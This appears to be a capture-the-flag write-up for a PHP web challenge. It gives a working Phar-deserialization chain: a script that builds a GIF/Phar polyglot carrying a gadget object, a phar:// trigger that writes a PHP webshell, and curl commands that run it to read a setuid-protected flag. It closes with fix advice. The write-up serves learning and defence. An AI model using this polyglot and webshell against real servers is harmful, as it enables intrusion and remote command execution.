---
title: "NCTF 2026: The Archives of Togoville (phar deserialization)"
description: "A fake image that is really a Phar archive, with a PHP deserialization at the end."
date: 2026-11-30 10:10:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, web]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | NCTF 2026 (Togo National CTF) |
| **Category** | Web (easy, 100 pts) |
| **Flag** | `NCTF{e55ef24f68e24bc771f36a58}` |
| **Solved By** | **5KY11D01** |

---

![The Archives of Togoville: overview](/assets/img/posts/nctf/nctf-togoville-01-brief.svg){: .shadow .rounded-10 }


### The Archives of Togoville write-up

The prompt: "The Digital Archives of Togoville accept deposits, but only genuine images may be uploaded. King Mlapa III's seal is kept apart." Despite its "easy" rating, this chains several advanced ideas. The plan: upload a **fake image** that is actually a **booby-trapped Phar**, then force the server to open it with the **`phar://`** wrapper, which **deserializes** our object and **writes a webshell**; with the webshell we run **`/readflag`** (setuid root) to read the protected flag.

> The instance URL below is per-player and ephemeral.
{: .prompt-info }

#### Step 1: explore the application

```bash
curl -s https://exnqeeubjzdtg4f6.t.ctf.tg/ | grep -iE 'form|input|href|action'
```

```html
<form action="/upload.php" method="POST" enctype="multipart/form-data">
  <input type="file" name="document">
</form>
<a href="/verify.php">Verify a deposit</a>
```

`verify.php` takes a `source` parameter (a path) and opens it with `getimagesize()`. A `source=phar://...` triggers deserialization, which is our entry point. Uploads land in `/uploads/` (`/var/www/html/uploads/`).

#### Step 2: the gadget (reusable classes)

The server code exposes two classes:

```php
class DiskStore   { public $path; public $buffer; }
class RenderCache {
    public $dirty = true;
    public $store;
    public function __destruct() {
        if ($this->dirty) {
            file_put_contents($this->store->path, $this->store->buffer); // arbitrary file write
        }
    }
}
```

A `RenderCache` with `dirty=true` and a `DiskStore` pointing at a webshell path and content gives an **arbitrary file write** when the object is destroyed.

#### Step 3: build the GIF + Phar polyglot

`buildphar.php`:

```php
<?php
class DiskStore  { public $path; public $buffer; }
class RenderCache{ public $dirty = true; public $store; }

$p = new Phar('/tmp/exploit.phar');
$p->startBuffering();
// stub starts with the GIF magic bytes to fool getimagesize()
$stub = "GIF89a" . pack("vv", 1, 1) . "\x00\x00\x00" . "<?php __HALT_COMPILER(); ?>";
$p->setStub($stub);

$ds = new DiskStore();
$ds->path   = '/var/www/html/uploads/sh.php';
$ds->buffer = '<?php echo "SHELLOK:"; system($_GET["c"]); ?>';
$rc = new RenderCache(); $rc->dirty = true; $rc->store = $ds;
$p->setMetadata($rc);          // the trapped object lives in the metadata

$p->addFromString('a.txt', 'x');
$p->stopBuffering();
```

Build it (PHP forbids writing Phars by default), then copy it as a `.gif`:

```bash
php -d phar.readonly=0 buildphar.php
cp /tmp/exploit.phar /tmp/seal.gif
php -r 'var_dump(getimagesize("/tmp/seal.gif"));'   # -> image/gif (IMAGETYPE_GIF)
```

The file is seen as a genuine GIF yet is a trapped Phar.

#### Step 4-6: upload, trigger, use the webshell

```bash
# upload
curl -s -F "document=@/tmp/seal.gif;type=image/gif" https://exnqeeubjzdtg4f6.t.ctf.tg/upload.php
# {"status":"ok","stored":"/uploads/seal.gif"}

# trigger deserialization via phar:// -> __destruct writes sh.php
curl -s "https://exnqeeubjzdtg4f6.t.ctf.tg/verify.php?source=phar:///var/www/html/uploads/seal.gif"

# run the webshell
curl -s "https://exnqeeubjzdtg4f6.t.ctf.tg/uploads/sh.php?c=id"
# SHELLOK:uid=33(www-data) ...
```

#### Step 7: read the flag via `/readflag` (setuid root)

```bash
curl -s "https://exnqeeubjzdtg4f6.t.ctf.tg/uploads/sh.php?c=ls+-l+/readflag"
# SHELLOK:-rwsr-xr-x 1 root root 16880 /readflag    (the s = setuid, runs as root)
curl -s "https://exnqeeubjzdtg4f6.t.ctf.tg/uploads/sh.php?c=/readflag"
# SHELLOK:NCTF{e55ef24f68e24bc771f36a58}
```

**Flag:** `NCTF{e55ef24f68e24bc771f36a58}`

#### The logic and the flaws

The central flaw is **PHP object deserialization through the `phar://` wrapper**: the code runs `getimagesize()` on a user-controlled path, and any filesystem operation on a `phar://` path automatically deserializes the archive metadata. The code also exposes a ready-made **POP chain**: `RenderCache::__destruct()` performs `file_put_contents($store->path, $store->buffer)`, an arbitrary file write driven entirely by object properties. The "images only" check (`getimagesize`) is bypassed with a **GIF+Phar polyglot**: it starts with the `GIF89a` magic bytes yet is a valid Phar. The final privilege escalation rests on the **setuid-root** binary `/readflag`: the webshell runs as `www-data`, but `/readflag` runs as root.

#### How to fix every flaw

- **Never pass user input to a filesystem function that accepts `phar://`.** Allow-list `source` paths and block stream wrappers.
- **Do not expose gadget classes.** Avoid dangerous side effects in magic methods (`__destruct`, `__wakeup`) and never deserialize untrusted data.
- **Validate uploads for real.** `getimagesize` is insufficient against polyglots: re-encode images server-side, store files outside the web root, and forbid execution in the upload folder.
- **Forbid execution in `/uploads/`** (web-server config), so a dropped `sh.php` never runs.
- **Remove or lock down the setuid binary.** A setuid-root helper is a CTF artifact; apply least privilege so the web process can never read secrets.


![The Archives of Togoville: exploit run](/assets/img/posts/nctf/nctf-togoville-02-run.svg){: .shadow .rounded-10 }

---

*Challenge solved by **5KY11D01***
